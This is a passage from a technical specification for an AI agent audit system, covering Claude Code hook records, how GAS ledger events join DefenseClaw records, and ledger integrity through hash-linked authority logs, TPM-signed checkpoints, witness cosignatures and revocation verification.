(`CLAUDE_HOOK_SPLUNK_INDEX`, default `axis_cc_hook`), never to `audit.db` or the
main index. It is **not the record**: it runs in the agent's own process tree and
reports what the harness was about to send. It never decides; the connector does.
It sends through the Splunk sink (§14), with sourcetype `axis:cc_hook` and a HEC
token allowed only the hook index.

| Field | Description |
|-------|-------------|
| envelope, `identity` | as §2 and §8, with `ingest_source: "claude-code-hook"`; the identity is the connector's |
| `canonical` | always `false` |
| `harness` | `client`, `client_version`, Claude's `session_id`, `tool_use_id`, `tool_name`, `hook_event` |
| `command.argv_redacted` | the command, redacted as in §4 |
| `engine` | DefenseClaw's verdict in the `admission.engine` shape, `mode: "observe"`; `null` without DefenseClaw |

- **Join:** `harness.tool_use_id` joins the hook record to `axis.toolcall`. A
  hook record with no canonical partner means a call reached the harness but not
  the audit record, and should raise an alarm.
- **Provisional records:** the hook spools a provisional record before it asks
  DefenseClaw. One whose `engine.reason` is "the hook stopped before DefenseClaw
  answered" is a call whose hook was stopped (Claude Code can kill async hooks at
  session end).
- **Duplicates:** delivery is at-least-once, and the hook index can hold a
  provisional and a complete version of one event. Readers deduplicate on
  `event_id` and keep the complete one: a provisional version is superseded by
  any other version of the same event.

## 16. GAS and DefenseClaw records, side by side

GAS's ledger stays GAS's authority record and DefenseClaw's audit stays its own;
a SIEM joins them. What each field of one is on the other, and in §16.1 each
GAS event and the DefenseClaw record it joins (DefenseClaw's side as
DefenseClaw 1.0.6 filed it, in its `correlation_observations`, for the
sessions of `scripts/defenseclaw_lineage_probe.mjs`):

| Field | GAS | DefenseClaw |
|---|---|---|
| Session | `identity.session` | session id |
| Chat | `harness.conversation_id` (`axis.harness.conversation`); DefenseClaw's own as `admission.engine.agent_instance_id` | `ais-…` chat id |
| Agent | `harness.agent_id`, with `harness.client` / `client_version`; DefenseClaw's own as `admission.engine.agent_identity_id` | `agt-…` agent install |
| Turn | `trace_id` (§8) | `trace_id` |
| Call | `harness.tool_use_id` (`axis.toolcall`, `axis.outside_call`) | `tool_use_id` |
| Verdict | `admission.engine.evaluation_id` | `evaluation_id` |
| User | `identity.user` with `identity.user_source` (asserted today) | principal, assurance `verified` or `claimed` |
| Lineage | `campaign_id`, `lease_id`, `parent_lease_id` (session rows), `trace_id`, `request_seq` | root, parent and child agent and session ids; `root_session_id` is `campaign_id`, a subagent's `parent_session_id` the `identity.session` of the session whose turn its `parent_lease_id` is |
| Lifecycle | session start and end, turn (`llm.turn_classified`), model call, tool call, result (`llm.ingress`), compaction (`llm.compaction`), approvals | session start, each prompt, pre-tool, post-tool, sub-agent start and stop, stop |
| Policy | lease, envelope, AXIS `policy_digest` | effective policy digest, profile, rule ids |
| Decision | `admission.decision`, `decision`, `outcome`, `result.exit` | action (allow, ask, block), severity, findings |

So that both records carry the same session, turn, call and work, GAS names
them in what it sends DefenseClaw (`shared/admission/defenseclaw.js`): the
session as `session_id`, the call as `tool_use_id`, the turn as a W3C
`traceparent` on each request made in one (the session's trace on
`SessionStart` and `SessionEnd`; DefenseClaw puts a loopback caller's trace
id on its audit rows), and on the Claude Code hook route the work's root
lease as `root_session_id` and, for a subagent's session, the session that
started it as `parent_session_id` (`AXIS_PARENT_SESSION`, which
`scripts/spawn_subagent_session.sh` sets). DefenseClaw resolves that against
the sessions it has seen: it files the subagent's own agent under the parent
session's agent, one level down, and keeps the subagent's chains and
correlation under its own session id. A lease id there would name no session
DefenseClaw knows. DefenseClaw's `agt-…` and `ais-…` are its own: it derives
them from what it verifies about its caller and from the session id. From
1.0.6 its hook answer names both, and GAS keeps them on the call's
`axis.toolcall` as `admission.engine.agent_identity_id` and
`agent_instance_id`.
`scripts/defenseclaw_lineage_probe.mjs` checks what a running DefenseClaw
keeps of them, a subagent's parent included.

### 16.1 Each GAS event and the DefenseClaw record it joins

For each GAS event: what GAS sends DefenseClaw for it, the record DefenseClaw
files in answer (its bucket, and the event for a lifecycle record), and the
keys that join the two. "On" means `DEFENSECLAW_SESSION=on`, the unified
gateway's default when DefenseClaw is consulted; a request not marked "On" is
sent with it off as well. Every request made in a turn carries that turn's
`trace_id` in its `traceparent`.

| GAS event | GAS sends DefenseClaw | DefenseClaw record | Joined by |
|---|---|---|---|
| `axis.session_start` (§3.1) | On: `SessionStart`, with the session's trace | `agent.lifecycle` `session_start` | session id = `identity.session`; `trace_id` = the session's trace; `root_session_id` = `campaign_id` |
| `axis.session_start` of a subagent (`parent_lease_id` set) | On: `SessionStart` naming `parent_session_id`, as every hook request of that session does | `agent.lifecycle` `session_start`, and a `parent_of` relationship (`telemetry.ingest` `correlation.relationship.changed`) | as above, and `parent_session_id` = the parent session's `identity.session` |
| `llm.turn_classified` (§6.8), a prompt opening its turn | The prompt check. Off: a message on `/api/v1/inspect/tool`. On: `UserPromptSubmit` on the Claude Code hook route | `guardrail.evaluation`, then any `security.finding`; on, also `agent.lifecycle` `turn_start` and `model.io` `model.request` | `trace_id`; on, also session id |
| `llm.request` (§6.1) | Nothing: model calls do not go through DefenseClaw | none | none; within GAS, `trace_id` ties it to its turn |
| `axis.toolcall` (§3.2) | `PreToolUse` of `Bash` on the Claude Code hook route, before the broker commits the call | `guardrail.evaluation`, any `security.finding`, an `enforcement.action` when it refuses or holds the call, and `tool.activity` `tool_start` | `evaluation_id` = `admission.engine.evaluation_id`, one per call; `tool_use_id` = `harness.tool_use_id`; `trace_id`; session id; `root_session_id` = `campaign_id`; agent and chat: `defenseclaw.agent.identity.id` = `admission.engine.agent_identity_id`, `defenseclaw.agent.instance_id` = `admission.engine.agent_instance_id` |
| `llm.ingress` (§6.6), the proxy's row | The result check: a message on the inspect route | `guardrail.evaluation`, then any `security.finding` | `trace_id`; on, also session id |
| `llm.ingress` with `screen` `post_run` (on) | The run's report, as its `hook_event`: `PostToolUse`, `PostToolUseFailure` or `PermissionDenied`, with what the call returned. None for a call DefenseClaw refused | `tool.activity` `tool_end`, and a `guardrail.evaluation` of the result | `tool_use_id` = `ingress.tool_use_id`; `trace_id`; session id |
| `axis.taint` (§3.5), reason `defenseclaw_chain` (on) | Nothing of its own: the chain was found on a run's check or report | the `security.finding` of the `chain.*` rule | through the call it was found on: the `chain.*` rule id in `taint.rule_ids` is also in that call's `axis.toolcall` `admission.engine.rule_ids` or its `post_run` row's `consult.rule_ids`, which join as above |
| `axis.outside_tools` (§3.6), `axis.outside_call` (§3.7) | Each outside tool's definition, and each outside call's arguments, as a message on the inspect route | `guardrail.evaluation`, then any `security.finding` | `trace_id`; on, also session id |
| `axis.fetch.intent`, `axis.fetch` (§3.9.1) | The URL, as a message on the inspect route, before the GET | `guardrail.evaluation`, then any `security.finding` | `trace_id`; on, also session id; `tool_use_id` joins the page's `llm.ingress` |
| `axis.search` (§3.9.4) | Each query, as a message on the inspect route | `guardrail.evaluation`, then any `security.finding` | `trace_id`; on, also session id |
| `axis.approval.*` (§3.12) | Nothing | for a command DefenseClaw held (`confirm`), that call's `enforcement.action`; for a turn the catalog held, none; for a held page, none of its own | a held command's `seq` names its `axis.toolcall` in the same session, which joins by `evaluation_id` and `tool_use_id` |
| A turn's end (no ledger row of its own) | On: `Stop`, once the next prompt has opened a new turn, or at the session's end | `agent.lifecycle` `turn_end` | the ended turn's `trace_id`; session id |
| `axis.session_end` (§3.3) | On: `SessionEnd`, with the session's trace | `agent.lifecycle` `session_end` | session id; `trace_id` = the session's trace |
| `llm.compaction` (§6.9), `axis.harness.conversation` (§3.8) | Nothing | none from GAS | none |

- Off, a prompt, result or outside-tool check names no session DefenseClaw
  reads: the inspect route takes it only from `X-DefenseClaw-Session-Id`,
  which GAS sends when on. Those checks join on `trace_id`.
- A call DefenseClaw refused is not reported, so its `axis.toolcall` joins only
  the `PreToolUse` evaluation.
- `tool_use_id` is the harness's (Claude Code sends one). For a client that
  sends none, GAS gives DefenseClaw an `axis-…` id that the ledger does not
  keep, and the call joins by `evaluation_id` alone.
- Agent and chat join through the call. DefenseClaw derives `agt-…` and
  `ais-…` itself, and from 1.0.6 its hook answer returns them, as it returns
  `evaluation_id`: GAS records them on the call's `axis.toolcall`, on the row
  that also carries GAS's own `harness.agent_id` and
  `harness.conversation_id`. Only ids of DefenseClaw's shape (the prefix and
  hex digits) are kept, and an answer without them, from DefenseClaw before
  1.0.6, leaves both out. DefenseClaw derives `agt-…` from the caller it verifies,
  which for every GAS call is GAS's gateway, so every GAS call on a machine
  names the same one; with its trusted-connector setting it derives it from
  the person GAS names.

One session's GAS rows, from the ledger or from Splunk's witness copy:
`node scripts/audit_read.mjs --store sqlite|splunk --session <id>`.

---

## 17. Ledger integrity: authority log, checkpoints, witness

Freeze: `LINEAGE_IDENTITY_AUTHORITY_FREEZE.md` §7 (L4 envelope, rungs 1 and 7).
Operations: `stack/witness/README.md`.

**Authority log** (`authority_log`, `shared/authority_log.js`). One hash-linked
chain of authority transitions in the frozen L4 envelope: `seq`, `type`
(`mint` root · `hop` child · `renew` epoch bump, a legacy root's first expiry
(`op: touch`) or an identity stamp (`op: stamp`) · `revoke` to DRAINING then
REVOKED · `end` to COMPLETING or COMPLETED (`op: complete`), an idle cone
joining COMPLETED (`op: join`), or EXPIRED (`op: expire`) · `admission` key
gate), `lease_id`, `parent_lease_id`, `epoch`, `state`, `spec_id`, `prev_hash`,
`payload_sha256`, plus `payload` (canonical JSON: campaign_id, envelope,
policy_digest, egress, axis, cred_ref, principal_*, expiry and `ttl_sec` on
mint/hop, a subagent's `subagent_depth` on its hop, `authority_epoch` on
a lease that has one, and `succeeds` on a lease that replaces another; grant digests on
admission), `record` (the exact L4Record bytes) and
`head` (`SHA-256(prev_hash ‖ record)`). Written in the same transaction as the
STATE change. The per-call `renew` that fences an admit changes nothing and
writes nothing here. An admitted call slides its root's expiry (and its own,
for a child) and is not recorded here either: its `axis.toolcall.intent`
carries `expiry: {root_lease_id, root, lease, log_seq}`, `log_seq` being the
last `seq` before it. Every check that lets work through names the log
position it was taken at, `authority: {seq, head}` (the last record's `seq`
and `head`, read in the check's own write transaction or, in the broker, on
its one request thread): `axis.toolcall.intent` and its run receipt (the
admit), `axis.receipt.redeemed` (the redeem right before exec),
`axis.harness.intent` and `axis.harness.redeemed`, `axis.service.intent` and
`axis.service.redeemed` (a start's receipt and its redeem),
`axis.terminal.attach`, `axis.ticket.checked` (the credential proxy's and file
hop's question) and `axis.staging.fence` (the writer ordering a staged version
against revocation). Every other event only the broker writes is listed, with
why it is not a check, in `shared/revocation_proof.js` `NOT_CHECKS`. A revoke at a higher `seq` came after that check; at a lower or
equal one, the check saw it (`scripts/verify_revocation.mjs`). The revoked
lease's cone is it and every lease minted under it, sub-agents and their
turns included. Any check whose `head` is not the log's at its `seq` makes the
verdict `broken`. A check in the cone with no `authority` was written before
the desk recorded it: a cosigned checkpoint that has the check and not the
revoke shows it came first, and otherwise the verdict is at most `not_proven`.
Publish grants are `admission` records at mint
(`grant.mint`) and apply (`grant.apply`). A dependency (§12) is an
`admission` record of kind `lease.depends` on the receiving lease:
`source_lease_id`, `campaign_id` and the staging `commits` received (at most
16). A record that names a lease the log does not have, or the lease itself,
breaks the log. `shared/authority_log.vectors.json` pins the bytes.

On first open an existing ledger's leases and grants are recorded once as the
starting snapshot (`op: adopt`, with `legacy_authority_head`, the tip of the
older `authority_history` chain). A later open whose start marker is gone, or
whose log is empty under existing leases or grants, is broken, not re-adopted;
a started ledger that has minted nothing yet is simply empty. `authority_history` is still
written for its readers; checkpoints cover `authority_log`.

**STATE vs log.** The lease authority replays the log and compares every row
it acts on (lease and parent: epoch, state, parent, campaign_id, envelope,
policy_digest, egress, axis, cred_ref, subagent_depth, authority_epoch, succeeds, principal_*, expiry). The expiry it
expects is the latest of the log's (mint, touch) and the intents' for that
lease, ordered by `(log seq, event id)`. A row that disagrees refuses
(`block_reason=ledger_state_mismatch`). A grant row whose fixed columns or apply
outcome disagree reads as absent, so nothing publishes on it. At open,
`sink.integrity()` reports every mismatch; production refuses to start on one.

**Lease stamp** (`shared/authority_epoch.js`). The ledger's writer (the
broker process, or the gateway when it opens `AUDIT_DB` itself) stamps every
lease it mints with what it was granted under, `leases.authority_epoch` (the
column name the authority log format keeps; JSON `{v: 2, kind, label, row,
approved, tools}`): `kind` `turn` \| `child` \| `subagent`, `label` the catalog
row it came from (null for none), `row` that row's digest as it was in force
at the mint, `approved` whether it was minted on an approval, and on a turn's
lease `tools`, the outside MCP tools the gateway offered, each
`name@digest` of its definition.

What is in force is the catalog the writer loaded and pin-verified at start,
narrowed by the file as it is now: each row both have, at the narrower
envelope, with the egress and capabilities both grant, needing approval if
either does. A narrowing takes effect at once; a widening once a writer loads
it at its next start. A file that does not parse grants no row. A lease fits
while its row is there, its envelope, egress and capabilities are within what
that row grants (egress and capabilities only at the row's own envelope), a
catalog child's row still has an authority boundary, and it was approved if
the row now needs approval. The writer checks every stamped lease in force
once per change of the file and once at its start, before any admit, mint or
redeem, and revokes only those that no longer fit (`axis.authority.changed`,
which names the row version granted and in force and the field that changed).
A run admit on a turn's lease also revokes it when a tool is offered that its
stamp lacks (a withdrawn tool is fine). An edit of one row leaves the leases
of every other row alone: with Investigation and Testing children, narrowing
Testing ends Testing's lease and Investigation carries on.

When the turn's own lease no longer fits, the gateway mints a new turn lease
under what is in force (asking for approval again if the row now needs it)
and asks the writer to carry (`carryChildren`): each catalog child that still
fits and is within the new lease is minted under it with the same grant and
stamp, and the old one is revoked (`axis.authority.carried`). A child that no
longer fits, and a subagent's lease, end with the old turn lease. When only a
child was revoked, the gateway admits that label again under the turn's
lease. A call refused for this runs again once on what replaced its lease.

Three numbers are distinct. `lease_epoch` is the version of a lease's
authority since its work started, and fences its receipts. A lease revoked
because it no longer fits keeps its epoch; what replaces it (the turn
admitted again, a carried or re-admitted child) is a new lease id minted with
`succeeds` naming the old one, at the old one's epoch + 1: L100 at epoch 1, a
catalog edit, L200 at epoch 2, another, L300 at epoch 3. The lease row
(`leases.succeeds`) and the authority log's mint or hop record (`succeeds` in
its payload) name the predecessor, so an epoch above 1 is read with that link:
a reader or export that keeps `lease_epoch` keeps `succeeds` too, and the
writer takes `succeeds` only for a lease it revoked, or would revoke, for
authority. A new turn, or an approval replacing a held turn's lease, starts a
new count at 1. The stamp's `row` is the
version of the catalog row a lease holds. An approval's `authority_id` is the
turn's full set of row grants as in force and the tools offered: the gateway applies or
carries an approval only while it is unchanged (`epoch_changed`).

**Policy versions** (`shared/policy_versions.js`). Envelope policies, AXIS
capability definitions, lease limits and the admission rules are not stamped:
they are read on every call, so an edit applies at once without revoking a
lease, and `lease_epoch` does not move. The helper's redeem accepts only the
policy the lease is entitled to now. The writer records each file's version
when it changes (`axis.policy.changed`), so two calls on one lease that ran
under different rules are told apart by the versions between them; each call
names the version it ran under (`attestation.policy_digest`,
`admission.engine.policy_digest`, `admission.authority`). So a lease's
authority has three version lines: `lease_epoch` (its replacements), the
stamp's `row` (the catalog row it holds), and the policy files' versions.

The gateway loads the admission rules once per start and sends their digest
with each call; a production broker refuses a call judged by other rules
than its own (`rules_mismatch`), and outside production records both
(`admission.authority.rules`). Not covered: a subagent's lease is not carried. The work-root and leases minted
before this column have no stamp and are not checked.

**Checkpoints** (`ledger_checkpoints`, `shared/ledger_checkpoint.js`).
`authority_log` (record bytes by seq), `events` (stored `data` by id) and
`device_samples` (stored `data` by id) are RFC 9162 Merkle trees. A checkpoint
is canonical JSON `{v, kind:"gas.ledger.checkpoint", ledger_id, seq, time,
reason, prev, logs:{authority:{size,root,head}, events:{size,root},
device_samples:{size,root}}, key_id, alg:"ecdsa-p256-sha256"}`, signed with the
TPM key (`LEDGER_SIGNER=tpm`). One per interval when anything changed, a
heartbeat when idle, at start, stop and suspend (SIGUSR2), and right after a
committed revoke (`reason: "revoke"`; revokes committed before it starts share
it). Each goes to the
witness with a consistency proof from the last one the witness accepted.
The witness's cosignature on the first checkpoint whose authority log reaches
a revoke's `seq` is that revoke's receipt: the record was in the witness's
hands by its `witnessed_at`. `scripts/verify_revocation.mjs --lease <id>
--witness-key <pem> --witness-url <url>` checks it against the pinned witness
key and the witness's latest checkpoint for the ledger, with every check on
that lease and the leases under it. The worst verdict wins, and `holds` only
when every condition was shown:

| Verdict | Exit | Means |
| --- | --- | --- |
| `broken` | 1 | The evidence contradicts itself or the witness: the hash chain, a stamp's head, rows that differ from a witnessed checkpoint, a live ledger with fewer rows than the witness holds, a checkpoint of another ledger or not cosigned by the pinned key |
| `violated` | 1 | After the revoke: a check that said yes, a lease or publish grant minted in the cone, an apply that landed though the broker had refused it, or one with no check at all |
| `not_proven` | 2 | Nothing contradicts the revoke, but `gaps` names a condition not shown: no key, no latest checkpoint or a saved one older than `--max-age-s`, a copy that lags the witness (take a newer one), a revoke or check no checkpoint has yet, a yes that names no lease |
| `no_revoke` | 2 | The ledger is complete against the witness and has no revoke of this lease |
| `holds` | 0 | Every condition was shown |

Exit 3 is a question that could not be asked: arguments, an empty or
unreadable key, no such ledger or checkpoint file. The key is IT's to hand
out, never the ledger's; `witness_key_id` is its fingerprint. `revoke.desk_time`
is in no hash and is only the desk's word: the time the witness vouches for is
`witness.witnessed_at`. A turn's end is recorded as a revoke (its record names
the command `turn-end:<lease>`, or `turn-over:<lease>` once the turn is over),
and a later turn may release what it had staged: that `axis.staging.fence` is
listed under `turn_releases` and is no violation, if nothing the turn's lease
was minted under had been revoked and no separate stop of it came first. On
the same terms, once the turn is over (`turn-over`), a mail check that names
the turn's lease in `turn_over`, and no lease under it, is listed under
`turn_mails` and is no violation: a mail the turn had confirmed may still go
out (§ the mail check above). A push the remote turned down also spends its grant
(`grant.apply`): it is listed under `not_landed`, by the outcome in
`publish_grants` held to the digest in the log.
`merkle_tiles` / `merkle_state` cache subtree hashes; a rolling audit re-reads
rows against them on timed checkpoints, not on a revoke's, which goes to the
witness first. `ledger_meta.ledger_id` is the id IT enrolls.

**Witness** (`stack/witness/`). Off the desk, hashes only. It accepts a
checkpoint only from a key IT enrolled for that ledger, and only if every log
extends what it already holds. Alarms: `not_enrolled`, `unknown_key`,
`revoked_key`, `bad_signature`, `malformed`, `fork`, `prev_mismatch`,
`rollback`, `inconsistent`, `self_reported`, `silence`.

**Attested checkpoints** (`broker/attestation.js`, `witness/attestation.js`,
`shared/tpm_attest.js`; operations in `stack/witness/README.md`). At start,
before its first checkpoint, the broker extends four measurements into one
TPM PCR (`GAS_ATTEST_PCR`, 15; 8 to 15): `code`, `catalog` (with the authority
manifest that signs it), `axis_policy` (the envelope policies, AXIS
capabilities and admission rules) and `lease_limits`. Each extension is
`SHA-256(canonical JSON {v, gen, component, digest})`, and each is also
written to `<ledger dir>/attest-events.jsonl`. Each start is a new `gen`.
Before each checkpoint and quote all four are taken again, and any change is
extended first. The checkpoint's body then carries `measured`: `{gen,
pcr_value, components}`, what it was made under. For each checkpoint, the
witness issues a nonce (`POST /v1/ledgers/<id>/challenge`, a request signed
with the ledger key) and the broker submits a quote by its
attestation key over that PCR. The quote's qualifying data is
`SHA-256("gas-attest/1\n" ‖ nonce ‖ body_hash)`. The event log goes with it.
Once IT pins an AK for a ledger, the witness cosigns only a checkpoint whose
quote verifies and whose replayed log matches the PCR, and whose every
measurement IT pinned (a catalog: signed under a pinned catalog key). The
cosigned statement then carries `attestation`: `{status: "attested", trust
("ek-certified" | "owner-pinned"), ak_key_id, pcr, pcr_value, generation,
measurements, catalog_manifest}`. A checkpoint the witness cosigned for a
ledger without a pinned AK carries `{status: "unattested", reason}`, and
so does one whose `measured` the quoted log does not pass through: it was made
before the last reboot, or names none (alarm `made_unattested`, not a
refusal). Further alarms: `unattested`, `ak_unpinned`, `quote_signature`, `quote_binding`,
`pcr_mismatch`, `measurement_incomplete`, `measurement_unpinned`,
`catalog_unsigned`, `nonce_unknown`, `nonce_expired`, `nonce_reused`.
`ledger_checkpoint.mjs verify` reports a verdict per witnessed checkpoint:
`attested`, `witnessed_not_attested`, `not_witnessed` or
`cosignature_invalid`. With `--require-attested` it fails unless
there is a checkpoint and every one is `attested`, checked under
`LEDGER_WITNESS_PUBKEY_FILE`. The measuring is done by the broker as it starts;
what this does not give is in the witness README.

**Events** (all `axis.ledger.*`, no row content):

| Event | When |
|-------|------|
| `axis.ledger.state_mismatch` | A lease or grant row disagrees with the authority log: `lease_id` or `command_id`, `field`, `row_value`, `log_value` |
| `axis.ledger.integrity` | Start found problems: `problems[]` (row counts vs tree, checkpoint chain, rollback, fork, a witness holding nothing for a ledger it acknowledged; in production also a witness that could not vouch for the ledger) |
| `axis.ledger.rollback_override` | Started despite those, with `LEDGER_ROLLBACK_OVERRIDE`: `reason`, `problems[]` |
| `axis.ledger.audit_failed` | The rolling audit found a row that differs from what was checkpointed: `log`, `leaf`, `row_key`, `problem` (also self-reported to the witness; held and resent while the witness is unreachable) |
| `axis.ledger.witness_refused` | The witness refused a checkpoint (a 4xx): `seq`, `alarm`, `detail`. Submission stops until restart, except for `not_enrolled`, `unknown_key` and `ak_unpinned` (waiting for IT) and `nonce_unknown` and `nonce_expired` (a witness restart); those are retried every 60 s. No answer, or a 5xx from it or a proxy, is not a refusal: the same checkpoint is sent again, by the timed ticks after 30 s doubling to at most 300 s, and by the next revoke at once |
| `broker.attestation.measured` | The broker extended measurements into the attestation PCR: `gen`, `pcr`, `pcr_value`, `ak_key_id`, `components` (component → `sha256:` digest; at start all four), and `remeasured: true` on one taken before a quote, which names only the components that changed since. The catalog's signed manifest is in the event log (`attest-events.jsonl`), not here |
| `broker.attestation.unattested` | Outside production, the broker runs without attestation: `reason` (`GAS_ATTEST` unset or `off`, no AK, the TPM unreachable). Every checkpoint it then submits is unattested; production refuses to start instead |
| `axis.ledger.witness_unreachable` | Start could not ask the witness for its latest checkpoint: `error`. Production then refuses to start unless `LEDGER_ROLLBACK_OVERRIDE` names a reason. Later, checkpoints wait unsent: `error` says why (no answer, no nonce, or the TPM gave no measurement or quote), once per reason until one is taken |
| `axis.ledger.witness_untrusted` | A witness answer was not cosigned by `LEDGER_WITNESS_PUBKEY_FILE`: `seq`. At start, production then refuses as above |
| `axis.ledger.revoke_unwitnessed` | A revoke's checkpoint was not acknowledged by the witness, or could not be made (the TPM did not sign; `seq` is then null): `seq`, `authority_size`, `error`. The revoke holds regardless; the checkpoint is sent, or made, with the next ones |
| `axis.gateway.layout` | A gateway started as a program: `layout` (`system` or `user`), `uid`, `code_root`. `user` is a run the desk user could change (`shared/gas_layout.js`) |
| `broker.authority_manifest` | The broker started under the signed authority manifest it accepted (`GAS_AUTHORITY_MANIFEST`, `shared/authority_manifest.js`): `version`, `manifest_digest`, `key_id`, `created_at`, `created_by`, `floor` (the lowest version it would take: the anchors' `min_version` or the highest version these rows already hold) and `files` (each authority file's `sha256:` as the manifest names it). Every lease it mints carries `version`. A later start refuses a lower version, and a different manifest under a version already recorded |

**Who can write it.** Under `GAS_LAYOUT=system` (the default; the installed
services) the ledger belongs to the broker's account (`gas-broker`, mode 0600
in a 0700 directory) and the code, Node and policies to root, so a process
running as the desk user cannot open or change any of it, and the gateway's
account (`gas`) reaches it only through the broker's gateway socket, whose
group holds `gas` and the broker alone. Readers get
`LEDGER_SNAPSHOT_DIR/audit.db`, a consistent copy in rollback-journal mode
written after a checkpoint at most once per `LEDGER_SNAPSHOT_INTERVAL_MS` and
after every stop. A ledger moved to a new writer (`promote_ledger.sh`, freeze
§8.6) leaves a tombstone at its old path; a sink refuses to open it and its
writer (the broker, or a gateway on its own ledger) refuses to start on it.
That writer runs the STATE check at open and the checkpoints; a gateway with
`GAS_BROKER_SOCKET` runs neither, and the broker cannot be asked by a client
to write an `axis.ledger.*` event.

What this does not cover yet: rows written since the last checkpoint that left
the desk, a live writer recording false history going forward (writer ≠ signer,
freeze rung 4), and root on the desk (the witness catches what root rewrites).

---

## Terms of Use

AMD Solution Blueprints are released under the MIT License, which governs the parts of the software and materials created by AMD. Third-party Software and Materials used within the Solution Blueprints are governed by their respective licenses.
